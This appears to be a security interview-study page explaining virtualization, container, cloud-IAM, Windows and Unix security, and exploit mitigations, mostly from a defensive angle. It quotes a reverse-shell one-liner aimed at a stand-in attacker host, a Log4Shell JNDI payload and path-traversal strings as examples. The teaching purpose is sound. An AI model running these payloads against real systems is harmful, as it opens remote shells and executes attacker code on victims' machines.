---
title: "Infrastructure, OS and mitigations"
lead: "Hypervisors, containers, cloud identity, Windows and Linux internals, and the exploit mitigation arms race."
order: 3
level: 2
---

## What is the difference between a Type 1 and Type 2 hypervisor, and why does it matter for security?

**Headline:** A Type 1 (bare-metal) hypervisor runs directly on hardware; a Type 2 (hosted) hypervisor runs as an application on top of a host OS. The extra layer in Type 2 widens the attack surface.

**Depth:** A hypervisor (VMM) multiplexes physical hardware among guest VMs and enforces isolation. Type 1 (Xen, KVM as used in cloud, ESXi, Hyper-V) sits on the metal — the only trusted computing base beneath the guests is the hypervisor plus a thin management domain (e.g. Xen dom0). Fewer layers means a smaller TCB and fewer places for a bug. Type 2 (VirtualBox, VMware Workstation) runs as a process under a full host OS (Windows/Linux/macOS). Now the guest's isolation depends on both the hypervisor *and* the entire host kernel, drivers, and userspace — any host-OS privilege escalation can undermine guest isolation, and the host OS itself is a huge attack surface. Cloud providers use Type 1 for density and because the isolation boundary is the product they sell. The security-relevant invariant is the same: a guest must never be able to reach the hypervisor or a sibling guest. Breaking that is "VM escape."

**Follow-up trap:** *"So Type 1 is always more secure?"* Not intrinsically — a bug in a Type 1 hypervisor's device emulation (e.g. QEMU's VENOM floppy-controller bug, CVE-2015-3456) is catastrophic because it breaches the primary tenant boundary. Type 1 reduces *surface* but concentrates *blast radius*: one hypervisor bug can compromise every tenant on the host.

## What is hyperjacking?

**Headline:** Hyperjacking is installing or subverting a hypervisor beneath the target OS so the attacker controls everything above it, often invisibly.

**Depth:** Two flavours. (1) A rogue hypervisor is inserted under a running OS (the "Blue Pill" concept by Rutkowska) — the victim OS keeps running but is now a guest, and the malicious VMM can inspect memory, keystrokes, and I/O while being hard to detect from inside the guest, since the guest has no privileged vantage point below itself. (2) An attacker who already breached a legitimate hypervisor uses that control to pivot across all hosted VMs. Because the hypervisor is the most privileged software on the box, hyperjacking gives near-total, stealthy control. Detection relies on timing side channels (virtualization adds measurable overhead to certain instructions), hardware roots of trust (measured boot / TPM attestation), and the fact that modern CPUs with nested-virt make "am I virtualized?" checks less reliable for defenders. The mitigation is a hardware-anchored chain of trust: secure/measured boot verifies the hypervisor before it loads.

**Follow-up trap:** *"How would code inside the guest even know it was hyperjacked?"* It largely can't with certainty — that's the point. It can look for timing anomalies on trapping instructions (CPUID, RDTSC discrepancies) or hypervisor-present CPU bits, but a sophisticated VMM spoofs these. This is why the trust decision must be made *outside* the guest via remote attestation against a TPM.

## Compare containers, VMs, and clusters. Why is a container's boundary weaker than a VM's?

**Headline:** VMs virtualize hardware and each has its own kernel; containers virtualize the OS and share the host kernel; a cluster orchestrates many containers/VMs across machines. Sharing the kernel makes the container boundary softer.

{% include diagram.html id="containers" %}

**Depth:** A VM boundary is enforced by the CPU (VT-x/AMD-V) and the hypervisor: the guest kernel talks to virtual hardware, and escaping requires breaking the hypervisor. A container is just a set of Linux processes whose *view* of the system is restricted by two kernel features: **namespaces** (isolate what a process can *see* — PID, mount, network, UTS, IPC, user, cgroup namespaces each virtualize one global resource) and **cgroups** (control what it can *use* — CPU, memory, PIDs, I/O limits). Crucially, all containers on a host call into the *same* shared kernel via the *same* syscall interface. That syscall surface (hundreds of calls) is the attack surface: a single kernel vulnerability reachable from an unprivileged container can be exploited to escape to the host, affecting every container. A VM only exposes the much narrower hypervisor/virtual-device interface. So the security ordering is roughly: separate physical hosts > VMs > containers, trading isolation strength for density and startup speed. A **cluster** (e.g. Kubernetes) adds a control plane, shared networking (pod networks, service accounts), and secrets distribution — new lateral-movement paths on top of the per-node isolation choice.

**Follow-up trap:** *"How do you make containers closer to VM-grade isolation?"* Shrink or wrap the shared-kernel surface: seccomp-bpf to whitelist syscalls, user namespaces so container root ≠ host root, gVisor (a userspace kernel that intercepts syscalls) or Kata/Firecracker (run each container inside a lightweight micro-VM). These re-introduce a hardware or software boundary the plain-container model lacks.

## How do containers and VMs get network access, and how does that enable escape or lateral movement?

**Headline:** VMs use virtual NICs bridged/NATed by the hypervisor; containers use virtual ethernet pairs into host bridges or overlay networks. Misconfigured networking and over-broad host access are the usual pivot points.

**Depth:** A VM's network namespace is a virtual device backed by the hypervisor, which bridges to physical NICs or NATs traffic. A container gets a network namespace with a `veth` pair — one end inside, one plugged into a host bridge (e.g. `docker0`) or an overlay (VXLAN in Kubernetes). "Escape" via network rarely means breaking virtualization; it means reaching things you shouldn't: the host's Docker socket mounted into a container (`/var/run/docker.sock`) is instant host root; the cloud **instance metadata service** (169.254.169.254) is reachable from the pod and hands out the node's IAM credentials; the Kubernetes API server or kubelet is reachable on the pod network. Lateral movement then chains: land in a pod → hit metadata for the node role → use those cloud creds to enumerate and assume other roles → reach data stores. Real VM/container escapes (e.g. via a vulnerable virtual device, or a kernel bug from a container) drop you onto the host, and from the host you own every neighbour.

**Follow-up trap:** *"What single control blocks the most common container-to-cloud pivot?"* Blocking or gating access to the metadata endpoint (IMDSv2 with hop-limit 1, or a network policy denying 169.254.169.254 from pods), plus never mounting the docker/containerd socket into workloads. Most "container escape" incidents in the wild are actually credential theft via metadata, not kernel exploits.

## How does privilege escalation and lateral movement work in a cloud environment, including service-account abuse?

**Headline:** Cloud priv-esc is usually IAM-permission abuse, not memory corruption: you leverage an over-permissioned identity to grant yourself more, and you move laterally by assuming roles and reading credentials.

{% include diagram.html id="impersonation" %}

**Depth:** In cloud, the "kernel" is the IAM control plane. Escalation paths are permission-graph problems: an identity that can do `iam:PassRole` + launch a compute instance can attach a more powerful role to a machine it controls; `iam:CreatePolicyVersion` or `AttachUserPolicy` lets you widen your own grants; the ability to update a Lambda's code or its execution role lets you run as that role. Service accounts are the crown jewels because they're non-human, often long-lived, broadly scoped, and their credentials live where code runs (env vars, metadata, mounted files, CI systems). Lateral movement: compromise a workload → read its attached service account/role credentials → enumerate what that identity can reach (`iam:SimulatePrincipalPolicy`, or just try) → assume adjacent roles via trust-policy misconfigurations → pivot into data or another account. Google Cloud service accounts are especially chainable: if you can act as (impersonate / `actAs`) a more privileged service account, you inherit its permissions.

**Follow-up trap:** *"Why is this harder to detect than host malware?"* Every step is a legitimate, authenticated API call. There's no dropped binary — detection depends on behavioural analytics over CloudTrail/Audit logs (unusual `AssumeRole`, first-time API calls, cross-account access), and on prevention: least privilege, no wildcards, permission boundaries, short-lived credentials.

## What is GCPloit and what does it demonstrate about Google Cloud service accounts?

**Headline:** GCPloit is a proof-of-concept exploitation toolkit that chains Google Cloud service-account impersonation to escalate from a low-privileged account to project or org-wide control.

**Depth:** GCPloit (from Google's own security research demonstrations) weaponizes the fact that GCP permissions like `iam.serviceAccounts.actAs`, `getAccessToken`, and the ability to deploy code (Cloud Functions, Compute, Cloud Build) let one identity *become* another. The classic chain: you control service account A which can `actAs` service account B (more privileged); you deploy a Cloud Function that runs as B; from inside it you mint tokens for B; if B can act as C, you repeat, walking the impersonation graph until you reach the default Compute or Cloud Build service account, which is frequently Editor on the whole project. It illustrates that GCP's danger isn't one bug but the *transitive closure* of "can impersonate" edges — a graph most operators never map. The lesson mirrors BloodHound in AD: attackers think in graphs, defenders think in lists.

**Follow-up trap:** *"How do you defend against impersonation chaining?"* Treat `actAs`/`serviceAccountTokenCreator` as tier-0 permissions, disable default service-account key creation, scope the default Compute/Cloud Build SAs down (they're Editor by default — that's the root cause), and periodically compute the impersonation graph to find unintended paths to privileged accounts.

## What is site isolation and what class of attack does it defend against?

**Headline:** Site isolation puts each web origin in its own OS process so that even a fully compromised renderer, or a speculative-execution leak, can't read another site's data.

**Depth:** Browsers run untrusted JS; a renderer bug historically meant an attacker could read data from any tab in the same process. Site isolation (Chromium) makes the *process* the security boundary aligned with the *site* boundary, backed by the OS's process isolation. Its urgency spiked with Spectre: because Spectre lets code read arbitrary memory *within its own address space* via speculation + cache timing, the only robust fix for cross-site data is to ensure another site's secrets are never in the same address space. Site isolation enforces that, plus out-of-process iframes and filtering of cross-site responses (Cross-Origin Read Blocking) so sensitive cross-origin data never enters the renderer to begin with.

**Follow-up trap:** *"Why couldn't they just patch Spectre in JS?"* They tried (reducing timer precision, `performance.now()` jitter, disabling `SharedArrayBuffer`) but these only raise the bar — speculative leaks can be reconstructed with coarser timers. The durable defence is architectural: keep the secret out of the address space, i.e. process-level site isolation.

## Explain Spectre and Meltdown at a first-principles level.

**Headline:** Both exploit that CPUs do work *speculatively* before checking permissions, leaving secret-dependent traces in the cache that timing can recover — a microarchitectural side channel, not a software bug.

**Depth:** Modern CPUs execute out-of-order and speculatively: to keep pipelines full they guess branch outcomes and run ahead; if the guess was wrong or an access was illegal, they *architecturally* roll back so the program state looks correct. But the *microarchitectural* state — chiefly the data cache — is not rolled back. **Meltdown** abuses out-of-order execution around a privilege fault: a user-mode instruction reads a kernel address (which will fault), and *before* the fault retires, dependent instructions use that secret byte to index into an attacker array, pulling one line into cache. The fault is then handled, but the attacker times reads across the array; the fast (cached) line reveals the secret byte. It broke the fundamental user/kernel memory boundary and was fixed by KPTI (unmapping kernel memory from user page tables). **Spectre** abuses *branch prediction*: the attacker trains a branch predictor to mispredict, causing the victim to speculatively execute a gadget that reads memory it's allowed to touch but shouldn't reveal (e.g. past an array-bounds check — variant 1), leaking via the same cache-timing channel. Spectre is worse because it works *within* a victim's own permissions and is nearly impossible to fully patch in hardware; mitigations are per-gadget (lfence/speculation barriers, retpolines for indirect branches, and architectural separation like site isolation).

**Follow-up trap:** *"Meltdown vs Spectre — which is 'fixed'?"* Meltdown is largely fixed in silicon and via KPTI because it's a specific out-of-order fault-handling flaw. Spectre is a *class* rooted in speculation itself; you can't remove speculation without destroying performance, so it's mitigated case-by-case, not eliminated.

## What is BeyondCorp / zero-trust, and what does "trust the host, not the network" mean?

**Headline:** Zero-trust discards the idea that being *inside* the corporate network confers trust; every request is authenticated and authorized based on device and user identity, wherever it comes from.

{% include diagram.html id="beyondcorp" %}

**Depth:** The old "castle-and-moat" model gave implicit trust to anything on the internal LAN or VPN — breach the perimeter and you roam freely (the flat-network lateral-movement problem). BeyondCorp (Google's implementation) inverts this: there is no privileged network. Access to an application depends on (1) a strongly authenticated user, (2) a known, healthy, managed *device* (via a device certificate and posture check), and (3) fine-grained per-application authorization enforced at an access proxy. "Trust the host, not the network" captures the shift: the network location (office IP, VPN) tells you nothing; the *device's* verified identity and health are what gate access. This shrinks lateral movement because compromising one service on a network doesn't grant reach to another — each app independently re-verifies device + user + policy.

**Follow-up trap:** *"Doesn't a VPN already do this?"* No — a VPN authenticates you *onto the network* and then trusts you broadly inside it; it's perimeter thinking with a longer wire. Zero-trust removes the trusted interior entirely, authorizing each application access individually.

## Explain Log4Shell (JNDI lookup RCE).

**Headline:** Log4Shell (CVE-2021-44228) let attackers achieve remote code execution simply by getting a vulnerable Log4j library to *log* an attacker-controlled string containing a JNDI lookup.

{% include diagram.html id="log4shell" %}

**Depth:** Log4j supported message "lookups" — substitutions like `${...}` evaluated when a message is formatted. One lookup, `${jndi:ldap://attacker/x}`, told Log4j to resolve a name via JNDI (Java Naming and Directory Interface) against an attacker-controlled LDAP server. The LDAP response could point to a remote Java class, which older JNDI/JVM configurations would fetch and *instantiate*, executing the attacker's code. The lethal combination: (1) the trigger was *logged data* — any field an app logs (User-Agent, username, chat message) became an injection vector, so exploitation needed no auth and no special endpoint; (2) it chained a benign-seeming feature (lookups) with an unsafe legacy behaviour (JNDI fetching remote code); (3) Log4j is ubiquitous, so the blast radius was the entire Java ecosystem. Fixes: disable message lookups, remove the JNDI lookup class, upgrade Log4j, and JVM flags restricting remote class loading.

**Follow-up trap:** *"What's the root-cause lesson beyond 'patch Log4j'?"* Untrusted input reached a powerful, code-executing feature through an unexpected path (logging). The general defence is to treat *all* input as untrusted end-to-end — including data you merely log — and to keep dangerous capabilities (dynamic remote code loading) off by default. Feature richness in a logging library became a code-execution primitive.

## What are the main privilege-escalation techniques on hosts and how do you prevent them?

**Headline:** Priv-esc means turning limited access into higher privilege — via misconfigurations (SUID binaries, sudo rules, writable services), stolen credentials, or kernel/software exploits. Prevention is least privilege plus removing exploitable primitives.

**Depth:** Common Linux vectors: SUID/SGID binaries that can be coerced into running attacker commands (GTFOBins), overly permissive `sudo` entries, writable cron jobs or systemd unit files, world-writable paths in `PATH`, exposed capabilities, and kernel exploits (e.g. Dirty COW, a race in copy-on-write that let unprivileged users write read-only memory). Windows vectors: unquoted service paths, weak service permissions, DLL search-order hijacking, token impersonation, stored credentials, and abusing privileges like SeImpersonate. The pattern is always: find something running at higher privilege that low-privilege you can influence. Prevention: strict least privilege, minimize SUID binaries and audit sudoers, mandatory access control (SELinux/AppArmor) to contain even root-equivalent processes, prompt kernel patching, credential hygiene (no plaintext secrets, short-lived tokens), and integrity of service/cron definitions.

**Follow-up trap:** *"If an attacker gets root, is MAC pointless?"* No — SELinux/AppArmor can confine even a root process to a policy (a compromised web server root can't read `/etc/shadow` if policy forbids it). MAC decouples "am I root" from "what am I allowed to do," which is exactly what DAC can't express.

## Explain buffer overflows and then walk the mitigation arms race: DEP → ROP → ASLR → canaries → CFI.

**Headline:** A buffer overflow writes past an allocated buffer, corrupting adjacent memory (classically the saved return address) to hijack control flow. The defence history is a genuine attack↔defence arms race where each mitigation spawned the next attack.

{% include lab.html id="overflow" %}

**Depth**
*The vulnerability.* In C/C++ there's no automatic bounds checking. A `strcpy` into a fixed stack buffer with attacker-longer input overwrites the saved return address on the stack. Point it at attacker-supplied shellcode also placed on the stack, and on `ret` the CPU jumps into it. Classic "smashing the stack."

*Round 1 — DEP/NX (defence).* Data Execution Prevention marks the stack and heap non-executable (NX bit). Now the injected shellcode sitting in a data region won't run — the CPU faults on executing writable memory. Code-injection is dead.

*Round 2 — ROP (attack).* Return-Oriented Programming sidesteps NX by *not injecting code*. The attacker still controls the stack, so they chain existing executable snippets ("gadgets" — short instruction sequences ending in `ret`) already present in the binary/libc. By stacking return addresses, they compose arbitrary computation entirely from legitimate code. NX doesn't help because nothing new is executed. (return-to-libc is the simpler ancestor: return straight into `system()`.)

*Round 3 — ASLR (defence).* Address Space Layout Randomization randomizes the base addresses of the stack, heap, libraries, and (with PIE) the executable each run. ROP needs to know gadget addresses; if the layout is random, the attacker can't pre-compute the chain.

*Round 3.5 — attacks on ASLR.* Attackers respond with info-leak bugs (leak one pointer → derive the whole library base since relative offsets are fixed), brute force on 32-bit (too little entropy), or partial-overwrite tricks. So ASLR raises the bar but needs a leak to defeat.

*Round 4 — Stack canaries (defence).* A random "canary" value is placed between local buffers and the saved return address at function entry and checked before `ret`. A linear stack overflow that reaches the return address must first clobber the canary; the mismatch aborts the program. Combined with FORTIFY_SOURCE (compile-time bounds checks on known-size calls) this kills many classic stack smashes.

*Round 4.5 — bypasses.* Canaries only catch *contiguous* stack overwrites — they don't stop heap overflows, use-after-free, format-string writes, or direct overwrites that skip the canary; and a canary leak defeats them.

*Round 5 — CFI (defence).* Control-Flow Integrity constrains indirect jumps/calls/returns to a precomputed set of legitimate targets, so even if an attacker corrupts a pointer, they can't redirect execution to an arbitrary gadget. Hardware assists (Intel CET's shadow stack protects return addresses; Indirect Branch Tracking constrains indirect calls) make it cheap. This attacks ROP's core assumption that you can return anywhere.

The through-line: each defence removed one *capability* (execute injected data → reuse code → know addresses → linearly reach the return address → jump anywhere), and each attack found the next unconstrained capability. No single mitigation is sufficient; defence-in-depth (NX + ASLR + canaries + CFI + memory-safe languages) is why exploitation is now expensive rather than trivial.

**Follow-up trap:** *"What actually ends this arms race?"* Memory-safe languages (Rust, or safe subsets) that eliminate the underlying spatial/temporal memory errors, plus hardware memory tagging (ARM MTE, CHERI capabilities). The mitigations above make *exploiting* memory bugs hard; memory safety removes the *bugs*.

## How do you prevent directory (path) traversal?

**Headline:** Path traversal (`../../etc/passwd`) tricks an app into accessing files outside its intended directory; prevent it by canonicalizing and validating the resolved path against an allowed root, not by blacklisting `..`.

**Depth:** The bug: user input is concatenated into a filesystem path, and sequences like `../`, absolute paths, symlinks, or encoded variants (`%2e%2e%2f`, Unicode) escape the intended base directory. The robust fix is to *resolve* the final path (follow `..` and symlinks to a canonical absolute path, e.g. `realpath`) and then verify it still lives under the permitted base directory before opening it. Prefer mapping user input to an internal identifier (an allowlist / index) rather than using it as a filename at all. Naive defences fail: stripping `../` once can be defeated by `....//`, and decoding order bugs reintroduce the sequence. Defence in depth adds OS-level confinement (chroot, containers, least-privilege file permissions) so even a successful traversal reads little.

**Follow-up trap:** *"Isn't rejecting any input containing '..' enough?"* No — encodings, overlong UTF-8, symlinks, and legitimate filenames make blacklisting brittle. Canonicalize first, then check the *result* is inside the allowed root; validate the destination, not the input string.

## How do attackers get a shell / achieve RCE, and how is this categorized?

**Headline:** RCE means executing attacker-chosen code on a target; "getting a shell" is obtaining interactive command execution, typically via a bind shell (target listens) or, more commonly, a reverse shell (target connects back out).

**Depth:** RCE arises whenever untrusted input reaches an execution sink: command injection (input concatenated into a shell command), deserialization of untrusted objects, template injection, memory-corruption exploits, or feature abuse like Log4Shell. Once code runs, attackers want *interactivity*, so they spawn a shell. A **reverse shell** (target runs `bash -i >& /dev/tcp/attacker/port 0>&1` and connects outbound to the attacker's listener) is favoured because outbound connections usually bypass ingress firewalls and NAT. A **bind shell** opens a listening port on the target — simpler but often blocked by inbound filtering. Post-exploitation then upgrades the shell to a full TTY, establishes persistence, and pivots. The defensive framing: prevent the *sink* (parameterize/allowlist inputs, don't deserialize untrusted data), and constrain the aftermath (egress filtering to block reverse shells, least privilege so the shell is unprivileged, MAC to confine it).

**Follow-up trap:** *"Why is egress filtering underrated?"* Most defences focus on keeping attackers out (ingress). But reverse shells and C2 rely on the target reaching *out*. Restricting egress to known destinations breaks the most common shell-callback and data-exfil paths even after initial compromise.

## Why are local SQLite databases important in phone forensics?

**Headline:** iOS and Android store most app data — messages, contacts, call logs, location, browser history — in local SQLite databases, making them the richest forensic artifact on a phone.

**Depth:** SQLite is the default embedded datastore on mobile, so a forensic examiner pulls files like the iOS SMS `sms.db`, contacts, Safari history, and app-specific `.db`/`.sqlite` files. Beyond live rows, SQLite forensics recovers *deleted* data: deleted records often persist in freelist pages and unallocated space until vacuumed, and the write-ahead log (`-wal`) and rollback journal (`-journal`) can hold recent or overwritten content that is not in the main file (the `-shm` file is only the index for the write-ahead log). Examiners parse these structures directly (not just via `SELECT`) to reconstruct deleted messages and timelines. Timestamps (Unix, Mac absolute time, WebKit epoch) let them build activity chronologies.

**Follow-up trap:** *"If a user deletes a chat, is it gone?"* Often not — until the DB is vacuumed and the WAL checkpointed/overwritten, deleted rows linger in freelist/unallocated pages and the WAL. That's precisely what forensic carving targets.

## Explain the security-relevant pieces of Windows: registry, Group Policy, Active Directory, Kerberos, SMB/Samba, ROP, and BloodHound.

**Headline:** Windows security centers on a central directory (AD) authenticated by Kerberos, configured by the registry and Group Policy, with SMB for file/auth traffic — a rich, interconnected system that attackers map as a graph (BloodHound) and exploit.

**Depth**
- **Registry**: hierarchical config/database for OS and apps; security-relevant because it holds autostart keys (persistence), service configs, and (in the SAM/SYSTEM hives) password hashes that attackers dump for cracking or pass-the-hash.
- **Group Policy (GPO)**: centrally pushes settings/scripts to domain machines; powerful because a single malicious or misconfigured GPO can execute code across thousands of hosts — a top lateral-movement/persistence target.
- **Active Directory**: the domain directory of users, computers, and groups; the identity backbone. Compromising AD (esp. Domain Admin or the `krbtgt` account) is game over for the domain.
- **Kerberos (with AD)**: ticket-based auth. A user authenticates to the KDC, gets a TGT, and exchanges it for service tickets. Attacks: **Kerberoasting** (request a service ticket encrypted with a service account's password hash, crack it offline), **Golden Ticket** (forge TGTs with the stolen `krbtgt` hash — total, durable domain control), **Silver Ticket** (forge a service ticket), and Pass-the-Ticket.
- **SMB / Samba**: SMB is the Windows file-sharing/auth protocol; Samba is its Linux/Unix implementation. Security-relevant for lateral movement (admin shares, PsExec), NTLM relay, and famous vulns (EternalBlue/MS17-010 → WannaCry).
- **ROP**: return-oriented programming (see the mitigation arms-race answer) — the technique for exploiting memory-corruption bugs on Windows despite DEP.
- **BloodHound**: maps AD as a graph of principals and the relationships between them (group membership, admin rights, sessions, ACLs) and computes the shortest path to Domain Admin. It embodies the maxim "defenders think in lists, attackers think in graphs" — an unremarkable set of individual permissions can form a lethal chain.

**Follow-up trap:** *"What makes the Golden Ticket so dangerous compared to a stolen password?"* It's forged from the `krbtgt` key, so the attacker can mint valid TGTs for *any* user (including ones that don't exist) that the KDC will accept, bypassing password changes. Remediation requires rotating `krbtgt` *twice* — a stolen password is trivial to fix by comparison.

## Explain the security-relevant pieces of *nix: SELinux, kernel/userspace/permissions, MAC vs DAC, /proc, /tmp exec, /etc/shadow, LDAP.

**Headline:** Unix security rests on the kernel/userspace privilege split and file permissions (DAC), hardened by mandatory access control (SELinux/AppArmor); several filesystem locations (`/proc`, `/tmp`, `/etc/shadow`) are recurring security-critical touchpoints.

**Depth**
- **Kernel/userspace/permissions**: code runs in unprivileged userspace and requests privileged operations via syscalls into the kernel; the syscall boundary is the core security perimeter. Traditional access control is the classic user/group/other rwx bits plus SUID/SGID/sticky.
- **DAC vs MAC**: **Discretionary** Access Control — the resource *owner* sets permissions and can pass them on; this is the default Unix model, and its weakness is that a compromised process running as a user can do anything that user can. **Mandatory** Access Control — a system-wide policy the owner *cannot* override — is enforced by **SELinux** (type enforcement labels on subjects/objects) or AppArmor (path-based profiles). MAC confines even root: a policy can forbid the web server domain from reading `/etc/shadow` regardless of Unix permissions.
- **/proc**: a virtual filesystem exposing per-process and kernel state (`/proc/<pid>/mem`, `maps`, `environ`, `cmdline`). Forensically rich and security-sensitive — it can leak secrets from process memory/environment and is used both by defenders (introspection) and attackers (credential scraping).
- **/tmp exec**: `/tmp` is world-writable, so a common hardening step is mounting it `noexec,nosuid,nodev` to stop attackers dropping and running binaries from it; malware frequently stages in `/tmp`.
- **/etc/shadow**: stores salted password *hashes* (readable only by root), separated from world-readable `/etc/passwd`. Dumping it enables offline cracking; protecting it (and using strong hashes like yescrypt/bcrypt) is essential.
- **LDAP**: directory protocol for centralized identity (the Unix analogue to AD's directory; often the backend for network logins via SSSD/PAM). Security-relevant for auth, and vulnerable to LDAP injection when queries are built from unsanitized input.

**Follow-up trap:** *"If file permissions already restrict `/etc/shadow` to root, why bother with SELinux?"* Because DAC collapses the moment a process runs as root — any root-level RCE reads shadow freely. SELinux type enforcement can deny the *specific* compromised domain access even when it's uid 0, containing the breach. MAC defends against the "root = unlimited" assumption DAC can't.

## Explain the macOS "gotofail" SSL bug and MacSweeper.

**Headline:** "gotofail" was an Apple TLS bug where a duplicated `goto` statement skipped certificate signature verification, silently accepting forged certs; MacSweeper was early Mac scareware/rogue "cleaner" software.

**Depth**
- **gotofail (CVE-2014-1266)**: In Apple's SSL/TLS code a stray duplicated line — `goto fail;` `goto fail;` — meant the second unconditional goto always jumped past the crucial signature-verification step. The function then returned success without actually validating the server's key exchange signature, so a man-in-the-middle could present a certificate whose signature was never checked. It's a textbook case of (1) how a one-line error in security-critical C defeats the whole protocol, (2) why unconditional early-exit and missing braces around single-statement `if`s are dangerous, and (3) why the dead code after the second goto wasn't caught — compiler unreachable-code warnings and coverage testing would have flagged it.
- **MacSweeper**: one of the first pieces of macOS rogue security software (scareware) — it fabricated "problems" on the system and pressured users to pay to "clean" them. Its significance is cultural/security-awareness: it punctured the "Macs don't get malware" assumption and exemplifies social-engineering-based rogueware rather than a technical exploit.

**Follow-up trap:** *"What engineering practice would have caught gotofail?"* Enforced braces + `-Wunreachable-code`/static analysis (the code after the duplicated goto is provably dead), plus negative tests that assert verification *fails* on a bad signature. A test that only checked "valid cert works" would pass; you must test that invalid certs are *rejected*.

## What are patching, DEP, and ASLR, and why are they foundational mitigations?

**Headline:** Patching removes known vulnerabilities; DEP makes data non-executable to stop code injection; ASLR randomizes memory layout to make exploits unreliable. Together they raise exploitation cost from trivial to expensive.

**Depth:** **Patching** is the highest-leverage control — most breaches exploit *known* bugs with available fixes (e.g. EternalBlue, Log4Shell weeks after disclosure). Timely, tested patching (and inventory to know what to patch) closes the window. **DEP/NX** enforces W⊕X: memory is either writable or executable, never both, so attacker data can't be executed as code — killing classic shellcode injection (and forcing the pivot to ROP). **ASLR** randomizes base addresses of stack/heap/libraries/executable so an attacker can't hardcode where to jump, making code-reuse attacks require an additional info leak. They're "foundational" because they're broad, cheap, and compose: DEP forces code reuse, ASLR makes code reuse need a leak, and both buy time for patching.

**Follow-up trap:** *"Given ASLR needs 'only' an info leak to bypass, is it worth it?"* Yes — it converts a one-shot exploit into a two-stage one (leak + exploit), which eliminates whole classes of attackers and makes reliable mass exploitation far harder. Mitigations aren't binary walls; they're economic friction, and stacking friction is the strategy.

## What is the principle of least privilege and why does it matter?

**Headline:** Least privilege grants every user, process, and service only the permissions it needs for its task and no more, minimizing what an attacker gains from any single compromise.

**Depth:** It's the single most important architectural security principle because it bounds *blast radius*. A web server that only needs to read its content directory shouldn't run as root or have DB-admin rights; a CI service account that deploys one app shouldn't be project Editor. When (not if) something is compromised, least privilege limits lateral movement and data exposure. It manifests everywhere: minimal IAM policies (no wildcards), dropping Linux capabilities, running services as dedicated low-priv users, scoped/short-lived tokens, just-in-time admin access, and network segmentation. Its opposite — over-permissioning "to be safe / to avoid breakage" — is the root cause behind most cloud escalation chains (see GCPloit, default Editor service accounts).

**Follow-up trap:** *"What's the practical tension with least privilege?"* Operability and toil — tight permissions cause breakage and friction, so teams over-grant. The resolution is tooling: permission analyzers that recommend minimal policies from observed usage, permission boundaries, and JIT elevation, so least privilege is the *easy* path rather than a manual grind.

## What is code signing and what does it and does it not guarantee?

**Headline:** Code signing cryptographically binds software to a verified publisher and proves it hasn't been altered since signing; it guarantees *integrity and authenticity*, not that the code is *safe*.

**Depth:** The publisher signs a hash of the binary with their private key; the platform verifies the signature with the publisher's certificate (chained to a trusted CA) before executing. This ensures the code came from that identity and wasn't tampered with in transit or at rest, underpinning secure boot, app stores, driver signing, and OS gatekeepers. Limits: a signature says *who* and *unmodified*, not *benign* — signed malware exists (via stolen signing keys, e.g. Stuxnet, or malicious-but-signed publishers). Revocation is also hard: once a key is stolen, propagating revocation and re-establishing trust is slow. So code signing is necessary for a trust chain but must be paired with reputation, behavioural analysis, and key-protection (HSMs).

**Follow-up trap:** *"If signed malware exists, is signing worth it?"* Yes — it makes tampering and impersonation detectable, forces attackers to steal keys or burn a real identity (which enables attribution and revocation), and is the basis of secure boot/attestation. It's a trust *anchor*, not a malware scanner.

## What compiler-level security features exist (stack canaries, FORTIFY_SOURCE) and how do they help?

**Headline:** Compilers can insert runtime and compile-time checks — stack canaries, FORTIFY_SOURCE, PIE, RELRO, CFI — that turn many memory bugs into safe crashes instead of exploitable conditions.

**Depth:** **Stack canaries** (`-fstack-protector`) place a random guard between locals and the saved return address, aborting if a linear overflow corrupts it. **FORTIFY_SOURCE** (`-D_FORTIFY_SOURCE=2`) replaces calls like `memcpy`/`sprintf` with checked variants that know the destination buffer size at compile time and abort on overflow — cheap, targeted bounds checking. **PIE** (position-independent executable) lets ASLR randomize the main binary too. **RELRO** makes the GOT read-only after startup, blocking GOT-overwrite hijacks. **CFI** (`-fcf-protection`, `-fsanitize=cfi`) constrains indirect control transfers to valid targets. For development/testing, **sanitizers** (ASan/UBSan) catch memory and undefined-behaviour bugs. These convert exploitable primitives into crashes (availability hit, not compromise) and are effectively free to enable, so shipping without them is negligent.

**Follow-up trap:** *"Do these make C 'memory safe'?"* No — they catch *common* patterns (linear stack overflow, known-size overflows) but miss heap overflows, use-after-free, and info leaks. They're mitigations that raise cost; true memory safety needs a safe language or hardware tagging.

## Why encrypt firmware, and what does it protect against?

**Headline:** Encrypting firmware protects the confidentiality of the low-level code — hindering reverse engineering, cloning, and discovery of vulnerabilities/keys — and, combined with signing, defends the boot chain's integrity.

**Depth:** Firmware runs before the OS and is highly privileged; if an attacker can read it, they can reverse-engineer it to find exploitable bugs, extract embedded secrets/keys, or clone the device. Encryption raises the reverse-engineering bar (especially against physical extraction of flash chips). But confidentiality alone isn't enough: **signing/verified boot** provides the *integrity* half — the device only runs firmware signed by the vendor, blocking malicious firmware implants (which are stealthy and persistent, surviving OS reinstalls). The pair — encrypted *and* signed, anchored in an immutable hardware root of trust — protects both secrecy and authenticity of the most privileged code.

**Follow-up trap:** *"Isn't encryption security-through-obscurity?"* Confidentiality of firmware is a legitimate defence-in-depth layer, not the sole control — the *integrity* guarantee (signature verification against a hardware root of trust) is what actually prevents malicious firmware from running. Encryption slows attackers; signing stops them. You need both.

## What are Mandatory Access Controls and ACLs, and how do they differ?

**Headline:** ACLs are discretionary lists specifying which principals may perform which actions on a resource (owner-controlled); MAC is a system-wide policy enforced regardless of owner wishes. They operate at different levels of authority.

**Depth:** An **ACL** attaches to an object (file, bucket, registry key) enumerating principals and their allowed operations — finer-grained than classic Unix owner/group/other bits, and typically *discretionary*: the owner sets and can change them. **MAC** (SELinux, AppArmor, S:CI mechanisms) enforces a central policy that individual users/owners cannot override — e.g. labels and type enforcement that confine a process to exactly the operations its policy permits, even if it's root. The distinction is *who decides*: DAC/ACLs put the resource owner in control (flexible, but a compromised owner-process inherits all its rights); MAC puts a system administrator/policy in control (rigid, but contains compromise). Robust systems layer both: ACLs for day-to-day fine-grained sharing, MAC as a hard backstop that limits damage when DAC is subverted.

**Follow-up trap:** *"Give a case where ACLs are insufficient and only MAC helps."* A web server compromised via RCE runs as its own user; ACLs let that user read everything it owns (including secrets it needs). SELinux can confine the `httpd_t` domain so the exploited process still can't read `/etc/shadow` or write outside its docroot — a guarantee no owner-set ACL can provide once the owning process is attacker-controlled.

## Explain the "insecure by exception" philosophy.

**Headline:** "Insecure by exception" means systems are secure by default and any weakening is a deliberate, documented, justified exception — the inverse of "secure by exception" where security is bolted on case-by-case.

